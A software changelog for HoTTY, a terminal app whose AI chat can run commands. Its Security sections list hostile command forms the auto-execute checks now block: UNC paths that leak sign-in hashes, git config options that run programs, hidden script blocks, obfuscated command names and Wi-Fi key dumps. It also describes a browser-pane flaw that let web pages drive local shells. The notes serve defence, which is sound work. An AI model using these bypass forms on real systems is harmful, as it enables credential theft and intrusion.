  - a path to another machine given to a reading command — `\\host\share\…`, and the other spellings Windows accepts: `\\.\UNC\…`, `\\?\GLOBALROOT\…`, mixed slashes (`/\host\…`), and behind a switch such as `findstr /g:`. Opening one connects to that machine and sends your Windows sign-in hash;
  - more download and transfer tools, `openssl s_client`, and `git` commands that talk to a remote, in any option order (`git archive --format=tar --remote=…`, `git http-fetch`, `git send-pack`);
  - `git` told to run another program: `-c` / `--config-env` (which can set `core.fsmonitor`, `core.pager` or an alias to any command), `--exec-path=<dir>`, `grep -O`, `bisect run` and `submodule foreach`;
  - a command name hidden with quotes, escapes or variables (`c""url`, `c\url`, `$IFS`, `$CMD`, `%VAR%`, `!VAR!`).
- **Quoting an option no longer hides it.** The checks on `dig @server`, `ping -p` and the options above now read a command the way the program receives it, so `dig "@203.0.113.5" …` or `ping ^-p …` asks like the plain form.
- **Network tools auto-run only in their read forms.** `ip`, `ifconfig`, `route`, `arp` and `netsh` are judged by the forms that only show something. The old list of write words missed abbreviations (`ip r de default`), capitals (`route DELETE`), `--` and shortened options (`ip --family inet link set …`), and forms with no verb at all (`ifconfig eth0 10.0.0.5`). `sysctl -p` and setting the clock with `date` also ask now. The checks on `dig`, `nslookup`, `host` and `ping` sending to a server you name now apply with every strategy.
- **A command with a variable no longer runs on the whitelist alone,** because the shell or cmd rewrites it before it runs: `$HOME`, `${x}`, `%NAME%`, `%NAME:~0,1%`, `!NAME!`. With Hybrid the AI judges it; with Static you are asked. A `$` inside single quotes stays literal (`sed -n '$p'`), and `date +%Y%m%d` still runs on its own.

## v2.1.4-beta2

**Automatic command execution no longer shows a saved Wi-Fi key to the AI, and commands built from cmd variables now ask.**

### Security

- **`netsh wlan show profile … key=clear` never runs on its own.** It prints the saved Wi-Fi password in plain text, and terminal output goes to the AI provider. This holds whichever safety-check strategy you pick, and also for the forms netsh accepts without the tag (`netsh wlan show profile corp clear`), with quotes or `^` mixed in, or abbreviated (`KEY=CL`).
- **netsh asks unless it only shows something.** A bare `netsh`, `netsh wlan` or `netsh -c show` opens netsh's own prompt, where the next line is typed out of sight of the checks; text piped into `netsh` is treated the same way. `-a` and `-f` (commands from a file) and `-r` (another machine) also ask on every strategy.
- **cmd variables stop automatic execution.** cmd rewrites `%NAME%`, `%NAME:~0,1%` and `!NAME!` before a command runs, so the words that run are not the ones that were checked. A command containing one no longer runs on the whitelist alone, and a command name built from `$`, `%` or `!` asks on every strategy. `date +%Y%m%d` and similar date formats still run on their own.

## v2.1.4-beta1

**Automatic command execution closes more ways for a command to slip past its safety checks, and HoTTY drops duplicate crypto libraries and HTTP/2.**

### Improvements

- **Fewer libraries in the build.** The encryption and Windows libraries now use the versions the SSH and app framework libraries already bring, so the older duplicates are gone. The HTTP client no longer includes HTTP/2; connections to AI providers, NetBox and the update check use HTTP/1.1. The Windows build compiles 492 crates instead of 510.

### Bug Fixes

- **A damaged .htree file no longer crashes the import.** A file whose encryption data has the wrong length is reported as an error.

### Security

- **Automatic command execution is stricter.** These now always ask, whichever safety-check strategy you pick:
  - a PowerShell script block `{ … }` outside quotes, which PowerShell can run behind two whitelisted commands (`echo 1 | Get-Content -Path {iwr …}`);
  - a path to another machine (`\\host\share\…`) given to a reading command — opening it connects to that machine and sends your Windows sign-in hash;
  - an interpreter given code on the command line (`python -c`, `node -e`, `bash -c`, `cmd /c`, `pwsh -EncodedCommand`, a bare `powershell <code>`), and a program piped into a shell (`… | sh`, also behind `env` or `timeout`);
  - more download and transfer tools, `git` commands that talk to a remote, and `openssl s_client`;
  - a command name hidden with quotes, escapes or variables (`c""url`, `c\url`, `$IFS`).
- **Network tools auto-run only in their read forms.** `ip`, `ifconfig`, `route`, `arp` and `netsh` are judged by the forms that only show something. The old list of write words missed abbreviations (`ip r de default`), capitals (`route DELETE`), `--` and shortened options (`ip --family inet link set …`), and forms with no verb at all (`ifconfig eth0 10.0.0.5`). `sysctl -p` and setting the clock with `date` also ask now. The checks on `dig`, `nslookup`, `host` and `ping` sending to a server you name now apply with every strategy.
- **A command with a variable (`$HOME`, `${x}`) no longer runs on the whitelist alone,** because the shell rewrites it before it runs. With Hybrid the AI judges it; with Static you are asked.

## v2.1.3

**AI Chat can use a local LLM server on your PC or LAN, shows how full the model's context window is, and the SSH crypto libraries move past two timing-leak advisories.**

### New Features

- **Local LLM in AI Chat.** Settings → AI → AI Provider → **Local LLM** talks to any server with an OpenAI-compatible API — Ollama, LM Studio, llama.cpp, vLLM, llama-swap — on this PC or your LAN. Enter its address and, if the server needs one, an API key. The address and key are encrypted together, so the key is only ever sent to that address, and redirects are not followed. Model names are typed freely and the model list is shown as the server returns it. Nothing is billed, so only token counts are shown.
  - A server on this PC needs no data-sharing consent. A server on another machine asks once per host, and the prompt points out that an `http://` address is not encrypted.
  - Automatic command execution has its own safety-check setting for the local server. It defaults to rules only, so only whitelisted commands run on their own — small models do not always follow the one-command-per-reply rule.
  - A model that is still loading gets a longer wait before HoTTY gives up.
  - A failed connection says why: the server could not be reached, it needs a key, it is not an OpenAI-compatible API, or the address is not `http://` / `https://`.
  - A new theme colour for the local server's icon (`--provider-local`) can be changed in the custom theme creator.
- **See how full the context window is.** A small pie beside the cost in AI Chat shows how much of the model's context window the conversation uses; hover it for the exact token counts. It turns amber at 80% and red at 95%. It is not shown for local servers or models whose window size is not known.

### Security

- **SSH crypto libraries updated** (russh 0.64.1). The big-integer and constant-time helpers behind SSH key signing and verification could take measurably different time depending on secret values (RUSTSEC-2026-0387 in crypto-bigint, RUSTSEC-2026-0385 in ctutils). The update also brings russh's own fixes since 0.60, including a session panic when the two sides disagree on MACs and handler calls for channel IDs that were never opened. The fixed crypto-bigint 0.7.6 and ctutils 0.4.4 / 0.4.5 were published on 2026-10-23 by the same RustCrypto release workflow as earlier versions, and were taken ahead of the usual 14-day wait for crypto updates because the affected code is on HoTTY's SSH path.
  - An SSH host certificate is refused — HoTTY never asks for one — and ordinary host keys are checked against `known_hosts` as before.
  - Very old Ed25519 private keys in the non-standard format written by russh before 0.43 are no longer read. OpenSSH-format keys, including those HoTTY generates, are unaffected.
- **Other dependency updates:** DOMPurify 3.4.17 (two advisories) and tokio 1.51.6 (one advisory). HoTTY did not use the affected code paths on Windows.

## v2.1.2

**The AI Chat pane is rebuilt to match the other panes, the title bar follows your theme, and a pane header can be dragged to swap two panes.**

### New Features

- **Swap two panes by dragging a header.** Drag a pane's one-line header onto another pane or an edge bar, and the two trade places. The close button and the AI link on the header still click as before.
- **The title bar follows the theme.** On Windows 11 each HoTTY window paints its title bar in the theme's colours, and the minimise, maximise and close buttons turn light or dark to match. Two new theme colours, title bar background and title bar text, can be changed in the custom theme creator. A custom theme saved before this release uses its panel background and main text colour. Older Windows keeps the system title bar.

### Improvements

- **AI Chat looks like the other panes.** One toolbar runs across the top: the watched terminals on the left, each marked with the number of the pane showing it, and the execution mode and window buttons at the right end. "+" opens a menu of terminals to watch.
- **Execution mode is two buttons: Ask each time and Auto.** In Auto, a "Max N" button beside them opens the run limit, Pause and the safety settings; while paused it reads "Paused". The default is still Ask each time.
- **Command cards say first where they run** ("[1] Runs on sw-01"), then the verdict. The buttons read Run and Skip.
- **Clear Conversation moved to the conversation tab's right-click menu,** and it now always asks first. Conversation tabs are marked with an underline instead of a coloured fill.
- **A quieter message area.** No avatars; your messages sit on the right; the cost sits beside the model button; Send and Stop are a round arrow and a square. The token line under the input is gone.
- **The AI Watch button says "AI"** in a small frame instead of showing a circle, painted in the conversation's colour while watching.
- **The app icon has a white face,** so it stays visible on dark and light title bars alike.
- **Clearer file errors.** Problems reading or saving settings, SSH algorithm settings, the license list or the log folder read as sentences instead of raw Windows text. "Command Prompt" in the AI shell choice is now translated.

## v2.1.1

**Edge bars are numbered after the grid.** Every pane on screen now carries a number, edge bars included, in the order Ctrl+Tab moves through them.

### Improvements

- **Edge bars carry a number instead of a letter.** A left, right, top or bottom bar is numbered after the grid cells (left, right, top, bottom), so the mark in the dock's tab list, in the pane header and the Ctrl+Tab order all agree. With a 2×2 grid and the right bar shown, the right bar is 5.
- **Empty edge bars show their number** above "Drop Tab Here", as empty grid cells already did. When a pane is too short for the large mark — a top or bottom bar pulled thin — the number shrinks and sits beside the hint instead of being cut off.

## v2.1.0

**The v2.1.0 stable release, consolidating the v2.1.0 beta series: a new layout, an AI that can open its own terminals, NetBox in the host tree, and in-app version switching.** The tab bar is gone — tabs now live in a dock that sits on any edge of the window together with the icon column, and every New Session entry opens only what it needs. The four tool panes (Ping Monitor, Interface Traffic, File Server, Log Viewer) were rebuilt so that their state and Start/Stop sit in one place. The AI can now ask to open a PC shell or an SSH/Telnet session for itself, approved from a card in the chat, and AI Chat can move into a window of its own. The host tree can mirror NetBox's Regions and Sites and sort hosts into them by IP range; HoTTY can generate and manage SSH keys; and Settings → Versions installs any published release, forward or back. **If you use the Web Browser pane or AI auto-execute, read Security below** — this release closes holes in both.

### New Features

- **Dock on any edge.** The icon column and a vertical tab list are one block you can put on the left, right, top or bottom of the window, from the buttons in its header or by dragging it to an edge; it can also be narrowed to icons only. Tabs shown in a pane are listed first, each with its pane's number mark (the same mark sits at the top of the pane). Hidden tabs show their target, or the newest line of output that arrived while hidden, with a dot for connected, connecting, disconnected or new output. On the top or bottom edge the list never scrolls sideways; hidden tabs that do not fit go into one "More" menu. Settings → Appearance → Dock position replaces the old sidebar position.
- **New Session opens only what you picked.** "+ New Session" sits at the end of the tab list. SSH and Telnet open the host tree with an SSH / Telnet switch; Serial opens a small dialog with the serial form alone; GCP and Web open their lists. WSL, Command Prompt, PowerShell and Git Bash start straight from the menu — with several WSL distributions a list opens beside it, and a shell that is not installed is greyed out. The enabled tool panes are listed in the same menu, so everything that adds a tab is found where the tabs are.
- **Every pane has a one-line header** with its number mark, name and close button; a terminal's header also shows its target and the AI link.
- **AI-opened terminals.** When an investigation needs a terminal the AI does not have, it can request one: a **PC shell** on your computer (for `ping`, `tracert`, `nslookup` from where you sit) or an **SSH/Telnet session** to a device — typically a neighbour it found in CDP/LLDP output, or a host saved in your host tree, which it can name instead of giving an address. The request appears as a card showing the protocol, host, port, login name and where the password would come from; nothing opens until you approve it there. These sessions have no tab — their output goes to the conversation — and each shows as a chip you can turn into an ordinary tab whenever you want to take over. They close when idle, and always with their conversation or window. Saved credentials are used directly, so the AI names the target but never sees the secret. **Settings → AI** decides how much of this is allowed; the default asks for every request.
- **AI Chat in a window of its own.** The AI Chat pane can move into its own window and back, taking its conversations, the terminals they watch and any terminals the AI opened with it. The window can be pinned above other applications and remembers its size and place. A terminal tab's right-click menu gains **Watch in the AI Chat window**.
- **NetBox in the host tree.** Settings → NetBox connects to your NetBox with an API token and mirrors its Regions and Sites into a **NetBox** folder in the host tree, kept in step on demand and at startup. Site folders are named `<code> <site name>`, with the field holding the code chosen from your own server's fields. NetBox owns the folder names; your hosts and your ordering are never touched, and a site that disappears is marked rather than deleted. Only `GET` requests are made, and the token is encrypted and only ever sent back to the address it was issued for.
- **Sort hosts by IP range.** With **Use NetBox IP ranges to choose a folder** turned on, each synced folder carries its NetBox prefixes. Typing an address in the New Session form preselects the folder that covers it; a host's right-click menu can move just that host into its folder; and **Sort by IP Range…** on a folder's menu (or **Sort all hosts by IP range…** in Settings → NetBox) previews every move before making it. Where two folders claim the same range, HoTTY names both and moves nothing.
- **Folder details.** Selecting a folder shows where it came from in NetBox, its IP ranges, what it holds, and any host whose address falls outside every range on it.
- **Filter the host tree.** A box above the tree narrows it by folder name, host name or address (**Ctrl + F** to reach it). A match inside a collapsed folder is revealed, clearing the filter restores your folders, and dragging to reorder still works while filtered.
- **SSH keys made and managed inside HoTTY.** Settings → SSH Keys generates Ed25519, ECDSA or RSA key pairs as ordinary OpenSSH files in your `.ssh` folder, readable only by your account, and lists the keys already there. Each row can copy the public key, save it, or show the line to paste into `authorized_keys`. The private-key box in the connection forms (including Add Host, which can now also set a passphrase and a jumpbox) is a picker over the same keys, with **Generate a new key…** at the bottom.
- **Switch versions from inside HoTTY.** Settings → Versions lists every published release with its notes; each row has an **Upgrade** or **Downgrade** button. HoTTY downloads the installer, checks it against the SHA-256 checksum GitHub published for it, and runs it as HoTTY exits. Going back keeps your hosts, themes and credentials. The update notification opens this tab, and beta builds are told about newer releases again.
- **File Server shows the address devices should use.** The PC's own address (with a choice of network adapter) sits at the top with a copy button, and each running server shows what to type on the device.

### Improvements

- **The four tool panes share one look:** state (green running, amber waiting, grey stopped) and Start/Stop together at the right end of the toolbar, small choices as a row of buttons, no status bar at the bottom, and their state kept while the tab is hidden.
- **Ping Monitor:** targets are added in the last row of the table (Enter, or paste several lines) and removed with ×, taking effect at once. Each row shows its last 60 replies as bars (misses in red), loss and average, and the status in words. CSV recording can be switched while it runs; targets and interval are remembered for the next pane.
- **Interface Traffic:** before connecting only the form is shown, and one button connects and starts watching; while watching, the form folds into one line naming the device. Receive and send show a utilisation bar, the rate and a graph of recent polls; errors and discards appear only when they grew; click a row for a larger graph. SNMP v3 choices are buttons rather than drop-downs. Devices you used before are listed above the form. The default interval is 10 seconds and the wait for the first rates is counted down.
- **File Server:** TFTP and SFTP each start from a switch on their own card, the firewall is checked before a server starts, and uploads are a "Download only / Accept uploads" choice with the warning shown only while a running server accepts them.
- **Log Viewer:** the folder name is a button that opens another folder; files are grouped by day and named by the device or chat they came from, with a red dot on one still being written, which opens following its end.
- **Dialogs behave like windows.** All dialogs share one shell: they move by their title bar, resize from any edge or corner with the opposite edge holding still, and remember their size. A dialog holding a form no longer closes on a backdrop click, Tab stays inside the open dialog, and Escape closes only the frontmost one. A mistake in the New Session form is shown inside the dialog instead of in a separate message box.
- **AI Chat keeps its conversation and its place.** Moving the pane, switching the layout or hiding the sidebar no longer throws the conversation — or a reply still arriving — away, and the AI no longer re-identifies the device afterwards. The device is identified from what is on screen, two sessions to the same device are told apart (`core-01`, `core-01-2`), and an AI command runs only on the terminal its answer was written for. A command you ran by hand is marked "Executed".
- **Clearer messages.** NetBox connection tests say whether the address answered as NetBox, refused the token, or is not a NetBox API at all. File errors and a bad File Server folder read as sentences instead of raw Windows text, and error notifications no longer start with an internal category name.
- **Translated everywhere.** Tool-pane tab names, Serial and Command Prompt in the New Session menu, and the serial tab name follow the interface language.
- **AI Chat and Settings tab rows scroll** with arrows at the ends that appear only while the row overflows.
- **Smaller touches:** the SSH algorithm list is grouped by category, a new window comes to the front, disabled buttons in Settings look disabled, and the model name shows while the model list loads.

### Bug Fixes

- **AI Chat:** opening a new window stopped every AI reply; the AI Chat window could not be closed with its own button; clearing a conversation while two sessions to the same device were watched left it unable to answer; auto-execute could run a command after you switched to Ask, run it twice, or run commands from a reply cut off by Stop; command output could be cut short or go to the wrong conversation; answers interrupted by a provider error were stored as if finished, and Gemini/Vertex answers could lose words.
- **The "Watch in" picker did not close** when its own button was pressed again.
- **Command Prompt and PowerShell: Backspace deleted a whole word.** Local shells now get the byte that deletes one character.
- **A character split across two network reads came out as `�`** on screen, in logs and in what the AI saw.
- **A connection could not be stopped while it was still connecting,** and a host-key prompt for it could wait five minutes.
- **Telnet showed stray characters** when option negotiation arrived in pieces.
- **Ping Monitor:** no round-trip time on non-English Windows; monitors kept running after their window closed.
- **A rejected SSH password no longer costs a second failed login** against the device's lockout count.
- **An Escape on a menu or nested dialog closed the dialog behind it,** and Help opened before Settings was unstyled.
- **A Web Browser pane painted over dialogs** and over the dock's drop targets while the dock was being dragged.
- **Log Viewer:** CSV search highlight, match count and filter now agree; a Markdown highlight is sanitized again.
- **A stalled update download held a version switch for ten minutes** and could not be cancelled.
- **A custom theme could vanish** if HoTTY stopped mid-save.

### Security

- **A page opened in the Web Browser pane could call HoTTY's internal commands.** It could open a local shell and type into it, read from or type into your SSH sessions, or change settings. HoTTY now answers its commands only when they come from its own windows. If you have opened untrusted sites in the pane, updating is the fix.
- **AI auto-execute is much harder to talk into running something.** Only relevant with **Auto-execute safe commands** turned on (not the default):
  - Data-sending tools (`curl`, `wget`, `nc`, `nmap`, `Invoke-WebRequest`, `whois` and similar) never auto-run, however the AI rates them — including behind wrappers such as `bash -c`, `env`, `timeout`, `xargs`, `busybox`, `docker exec` or `find -exec`.
  - A bracket outside quotes stops auto-execution: PowerShell runs `echo (iwr …)` and `Get-ChildItem (Stop-Computer)` as two commands. (A device filter such as `| include (a|b)` now asks too.)
  - Whitelisted read tools no longer auto-run with an option that runs a program or writes a file — `rg --pre`, `sort -o`, `uniq IN OUT`, `tree -o`, `date -s`, `ipconfig /release`, FortiOS `diagnose … clear` and the like — and DNS lookups sent to a server named on the command line (`dig @server`) ask first.
  - An automatic action never fires on a conversation tab you are not looking at, and a command never falls back to a terminal it was not meant for.
- **Secrets are masked before the AI sees them.** Device configuration lines such as `password 7 …`, `enable secret 5 …`, SNMP communities, pre-shared keys, TACACS+/RADIUS/ISAKMP keys, Huawei ciphers, FortiOS `ENC` values and pasted private keys are now hidden.
- **Saved credentials go only where they were saved for.** An AI request is matched against a host-tree entry by port as well as host, so a Telnet password cannot be offered on another port.
- **A failed encryption can no longer save a password in the clear.** Encryption now fails closed: nothing is written if it cannot encrypt.
- **SSH credentials can no longer reach the log file** in any build, and passphrases are redacted from diagnostics.
- **Network paths are refused everywhere,** including mixed-slash forms (`\/server\share`), before Windows is asked about them — opening one would hand a hash of your Windows password to that server.
- **A jumpbox host is validated like a direct SSH host,** so a crafted value can no longer pin a host key for an unrelated host.
- **The TFTP server no longer reserves disk space on the sender's word** when uploads are enabled.
- **The version switcher only downloads from this project on GitHub,** checks every redirect, and verifies the checksum before running anything.
- **Less for a compromised page to reach:** unused commands and window permissions were removed, and development-tool dependencies with advisories were updated (none ship in the app).

## v2.1.0-beta12

**The tabs became a dock, and the four tool panes were rebuilt so each control says what it does.** The tab bar is now a vertical list kept together with the icon column, on whichever window edge you choose; hidden tabs show what they are connected to and their newest output. Each New Session row opens only what it needs, and Ping Monitor, Interface Traffic, File Server and Log Viewer now show their state and Start/Stop in one place.

### New Features

- **Dock on any edge.** The icon column and the tab list are one block you can put on the left, right, top or bottom, from the buttons in its header or by dragging it to an edge. It can also be narrowed to icons only. Settings → Appearance → Dock position replaces the old sidebar position.

- **Tabs on screen and hidden tabs.** Tabs shown in a pane are listed first, each with its pane's number mark (the same mark sits at the top of the pane). Hidden tabs show their target, or the newest line of output that arrived while hidden, with a dot for connected, connecting, disconnected or new output. On the top or bottom edge the list never scrolls sideways; hidden tabs that do not fit go into one "More" menu.

- **Every pane has a one-line header** with its mark, name and close button; a terminal's header also shows its target and the AI link.

- **New Session opens only what you picked.** SSH and Telnet open the host tree with an SSH / Telnet switch; Serial opens a small dialog with the serial form alone; GCP and Web open their lists. WSL, Command Prompt, PowerShell and Git Bash start straight from the menu with no dialog. With several WSL distributions a list opens beside the menu, and a shell that is not installed is greyed out.

- **File Server shows the address devices should use.** The PC's own address (with a choice of network adapter) sits at the top with a copy button, and each running server shows what to type on the device.

### Improvements

- **Ping Monitor:** targets are added in the last row of the table (Enter, or paste several lines) and removed with ×, taking effect at once. Each row shows its last 60 replies as bars (misses in red), loss and average, and the status in words ("Replying", "No reply", "Name not found"). The interval is a row of buttons; Record CSV can be turned on or off while running. Targets and interval are remembered for the next pane.

- **Interface Traffic:** before connecting only the connection form is shown; one button connects and starts watching. While watching, the form folds into one line naming the device. Receive and send show a utilisation bar, the rate and a graph of recent polls; errors and discards appear only when they grew. Click a row for a larger graph. Devices you used before are listed above the form, shared by every pane. The default interval is now 10 seconds, and the wait for the first rates is counted down. When the device stops answering, the status turns amber and the table fades.

- **File Server:** TFTP and SFTP each start from a switch on their own card; the firewall is checked before a server starts; uploads are a "Download only / Accept uploads" choice, and the warning appears only while a running server accepts uploads. The listen address moved under Details.

- **Log Viewer:** the folder name is a button that opens another folder. Files are grouped by day and named by the device or chat they came from, with a red dot on one still being written. A file still being written opens following its end; scrolling up stops it. Table / Text, Formatted / Text and All lines / Matching lines are two-way choices.

- **The four tool panes share one look:** state and Start/Stop together at the right end of the toolbar, no status bar at the bottom, and their state kept while the tab is hidden.

### Bug Fixes

- **A hidden Ping Monitor, Interface Traffic or File Server tab came back saying "Stopped"** while the monitor or server kept running in the background. It now comes back as it was.

- **Interface Traffic's "Remember these connection settings" never took effect** in a new pane. Saved settings are now kept per device; earlier saved entries are carried over once.

- **Help said Ctrl + N opens the connection dialog**, but nothing did. The line is gone; Ctrl + N stays with the terminal.

## v2.1.0-beta11

**An AI command runs only on the terminal its answer was written for.** A command without a `target=` used to go to whichever terminal had the focus when you pressed Run, so switching terminals in between sent it somewhere else. It is now tied to the terminal in focus when the answer arrived, and if that terminal is no longer watched by the tab, Run says it is not connected instead of picking another one. The rest are fixes from testing on real devices.

### Improvements

- **A command you ran says so.** Pressing Run now marks the card "Executed" and the button becomes "Run again", as auto-executed commands already were.

- **Connecting NetBox to an address that is not NetBox says "not a NetBox API".** It used to report "could not find the requested model (HTTP 404)" followed by the site's raw HTML. A real NetBox that answers 404 now says the API path is wrong, and an HTML error page is never shown.

### Bug Fixes

- **Moving AI Chat to its own window and back re-identified the device** on every watched terminal. The record of which terminals have been prepared now travels with the conversation.

- **The log folder asked for approval on every keystroke.** The path is now saved when you leave the field, so you are asked once, for the folder you meant, and an older approval dialog can no longer switch logging off.

- **Esc on the Host Tree's right-click menu closed the whole dialog** around it. It now closes only the menu.

## v2.1.0-beta10

**AI Chat keeps its conversation and its place.** Moving the AI Chat pane, switching the layout or hiding the sidebar used to throw the conversation away — and with it any reply still arriving — after which the AI started identifying the device all over again. Conversations now live outside the pane, so none of that touches them. Most of this release is fixes from a full review of AI Chat and from a round of testing on real devices: replies that stopped at "Thinking…", a cleared conversation that never answered again, an AI Chat window that would not close, and terminals the AI could not tell apart.

### Improvements

- **The AI can open a saved host by its name.** The AI never sees your host tree, so when you said "connect to core-01" it could only reach the host if you gave its address. A connect request that names a saved host now finds it by name (ignoring case, spaces, `-` and `_`) and connects to the address stored there, with that host's saved login. The same rules as for an address still apply: the protocol and any port the AI gave must match, and if two saved hosts share the name, nothing saved is used.

- **The connect card shows the login name.** A request to open a saved host now shows the user it will log in as.

- **Closing a conversation tab asks first** when it holds a conversation, and says how many AI-opened terminals will be disconnected with it.

- **Watched-terminal chips stay readable.** A chip keeps its name after the terminal disconnects, and two sessions to the same device are told apart (`core-01`, `core-01-2`) — in the chips and in what the AI is told.

- **The AI identifies the device from what is on screen.** The first request to identify a device now includes the terminal's current screen, and the instructions no longer lean towards Cisco. A second session to a device the AI already knows only has paging turned off; it is not identified again.

- **A new window comes to the front** when it opens.

- **The AI model shows its name, not its ID,** while the model list is still loading.

- **Ping Monitor:** with no log folder set, the pane offers a link to Settings instead of a sentence about it.

- **Error notifications drop the internal category heading** (`AIWindow`, `HostManager`, …); their messages say what failed.

- **AI Chat's wait Cancel button** now looks like every other Cancel in the chat.

- **More secrets are masked before the AI sees them:** TACACS+ and RADIUS keys, ISAKMP keys, Huawei `irreversible-cipher`, and SNMP `community read cipher`.

### Bug Fixes

- **Moving or re-laying out the AI Chat pane erased the conversation** and discarded a reply in progress; the persona also reverted. Fixed as described above.

- **Opening a new window stopped every AI reply in every window,** which then sat at "Thinking…" for three minutes.

- **The AI Chat window could not be closed** with its own close button.

- **Clearing a conversation while two sessions to the same device were watched left it unable to answer.** A late "stopped" signal from the cleared reply cut off the next one, so the device was never identified, and the AI then guessed the wrong vendor. Each send now carries its own ID, and a signal from an earlier send is ignored. Clearing also waits until the old reply has fully stopped.

- **The AI could repeat device identification** when it opened a terminal itself, and kept re-sending "turn paging off" between two sessions to the same device.

- **Terminals in another window and AI-opened terminals got mixed up.** A command meant for one could not find its target, a chip showed an IP address, and unwatching one terminal could shift another terminal's name so the next command ran on the wrong one.

- **Opening an AI-opened terminal as a tab from the AI Chat window** reported a failed connection and left it unusable. "Open in connection dialog" from that window created a terminal you could not see.

- **Auto-execute ran things it should not have:** a command still being classified ran after you switched to Ask or cleared the chat; Run during classification ran it twice; Pause did not stop the rest of a `sleep`; and a reply cut off by Stop or a timeout still had its commands executed.

- **Command output was cut short or went to the wrong place.** A line starting with `#` was taken for the prompt, and typing into a watched terminal while a command was running took its output.

- **A cleared or switched conversation could receive the old one's output,** from queued messages and polls left behind.

- **Stop before the first words left a phantom reply in the history,** and Stop could erase the draft in the input box.

- **A conversation went permanently broken** after an image went over the size budget, and a watched prefix over 1 MB froze the reply for three minutes instead of failing at once.

- **After moving AI Chat to its own window, the transcript log was written twice.**

- **"Watch in the AI Chat window"** skipped the busy check, did nothing when no AI pane existed, and could unwatch a terminal already being watched.

- **The executed/declined marks on commands disappeared** when the pane was moved.

- **A connection dialog prefilled by the AI kept that text** after you closed it without connecting, and the next shell inherited the name.

- **A hidden tab could not be shown again** when no pane was free, and its terminal stayed at 80×24.

- **Esc did not close a dialog** when a terminal had taken the focus back, and switching the layout from 1×1 to 2×2 could blank a local shell.

- **A dialog you had not moved stays centred** when the window is maximized.

- **Declining an SSH connect no longer lets the AI retry the same host over Telnet.**

- **Smaller AI Chat fixes:** queued questions were sent without the terminal context; cost was computed with the wrong model; closing one of two AI panes in a window unwatched every terminal; the idle sweep could close a worker that was running a command; a failed send produced two outcome messages; the same command twice showed both badges; and the consent screen kept reappearing after consent was withdrawn with messages queued.

- **Command Prompt and PowerShell: Backspace deleted a whole word.** These shells read the backspace byte HoTTY sent as Ctrl+Backspace. Local shells now get the byte that deletes one character; SSH, Telnet and serial are unchanged.

- **Log Viewer (CSV):** the search highlight, the match count and the filter now agree (`^fail$` used to highlight cells and then filter every row away), the current match is marked again after a refresh, and a file cut off at the row limit says so.

- **A search highlight in a Markdown log** is sanitized again after it is applied.

### Security

- **Dependency updates for advisories in development tools** (`undici`, `brace-expansion`, `source-map-js`). None of them ship in the installed app.

- **One fewer window permission.** Closing a window now uses only the permission it needs; the unused one has been removed.

## v2.1.0-beta9

**A page opened in the Web Browser pane could drive HoTTY itself. Please update.** A web page loaded in that pane could call the same internal commands HoTTY's own window uses — including the ones that open a local shell and type into it, and the ones that read and type into your open SSH sessions. It has been possible since the pane shipped, and it needed only that you open a hostile page, or a plain-`http` device page that someone on the network path had tampered with. It is closed in this release, together with three smaller holes found in the same review — **Security** below has the details. The rest of the release is fixes for things that went wrong only now and then: characters garbled mid-line, connects that could not be stopped, AI answers cut off by a provider error yet stored as finished, and Telnet negotiation arriving in pieces.

### Improvements

- **The host tree can be reordered while a filter is active.** Dragging used to be switched off whenever the filter box had text in it. It now works the same filtered or not: dropping before or after a host places it next to that host among all of its siblings, including the ones the filter is hiding, and dragging a folder moves every host inside it, hidden ones too. A host dropped into a collapsed folder now opens that folder, so the move is visible.

- **Error messages from saving files read as sentences.** A host key that could not be remembered, and an installer that could not be written during a version switch, used to show the raw Windows error text (`Access is denied. (os error 5)`); they now say what failed in plain words. An update download that fails no longer includes the download address in its message.

### Bug Fixes

- **A character split across two network reads came out as `�`.** Every connection type decoded each read on its own, so a multi-byte character (Japanese text, box-drawing lines) that happened to straddle two reads was garbled on screen, in the session log and in what the AI saw. The partial character is now carried over to the next read.

- **A connection could not be stopped while it was still connecting.** Closing its tab or its window did nothing until the connect finished, after which the session had no owner and its output could appear in every window; a host-key prompt for it could wait five minutes. Closing now abandons the connect, and no error toast is raised for a tab you closed yourself.

- **An AI answer interrupted by a provider error was kept as if it had finished.** When the provider reported an error part-way through a reply (an Anthropic "overloaded" error, for example) or blocked it (Gemini's safety filter, OpenAI's content filter), the cut-off text was shown and saved as a complete answer, and a blocked Gemini reply became an empty one. These now show as errors and the unanswered question is not left in the history. An empty answer is treated the same way — Anthropic would otherwise reject every later message in that conversation. The last piece of a reply was also lost when the provider's final event had no trailing newline.

- **Gemini and Vertex AI answers could lose words.** A reply spread over several parts was read from its first part only, and when that first part was the model's reasoning, the reasoning was shown as the answer.

- **AI Chat: New Chat and closing a tab did not stop a reply that was still arriving.** The stopped reply could land in the next conversation's history. Stop now also works while waiting for the provider's first words.

- **With AI Chat in its own window, an SSH host-key prompt could lock the chat.** The prompt also opened in the AI Chat window, where it could be neither answered nor closed. Host-key and IAP VM-start prompts now appear only in the window that owns the session.

- **Telnet showed stray characters after option negotiation.** A negotiation command split across two reads was dropped and its tail printed as text. Closing a Telnet tab also no longer waits for a timeout.

- **A stalled update download held a version switch for ten minutes and could not be cancelled.** Cancel now works during the download, and a download that receives nothing for 60 seconds fails.

- **Ping Monitor showed no round-trip time on non-English Windows.** The time was read from the English word `time=`; it is now read in any display language.

- **GCP IAP:** gcloud's output is still read and logged after the tunnel comes up, so the reason a tunnel later dies reaches the log, and that reader stops with the session. Two cache refreshes running at once can no longer write a mixed-up discovery cache.

- **Listing WSL distributions and detecting Git Bash flashed a console window.**

- **Closing a window with a Web Browser pane left a background task running** for as long as HoTTY stayed open.

- **A custom theme could vanish if HoTTY stopped mid-save.** The file is now written in full or not at all.

- **A jumpbox host key that could not be saved was silently ignored** after "Accept & remember". You now get the same warning as for a direct SSH host.

### Security

- **A page opened in the Web Browser pane could call HoTTY's internal commands.** The pane shows a remote page in a separate embedded view, and that view was believed to be cut off from HoTTY. It was not: the framework HoTTY is built on gives every embedded view the same command channel as the app's own window, and HoTTY's commands did not check which view was calling. A script on the page could therefore do anything HoTTY's interface can — open a local shell and type commands into it, type into or read from your open SSH sessions, accept a host key, or change settings and the host tree.

  HoTTY now answers its commands only when they come from its own windows; anything asked from inside the Web Browser pane is refused. Browsing works exactly as before. Using the hole took a page written specifically against HoTTY — nothing about ordinary browsing triggered it — but if you have opened untrusted sites in the pane, updating is the fix.

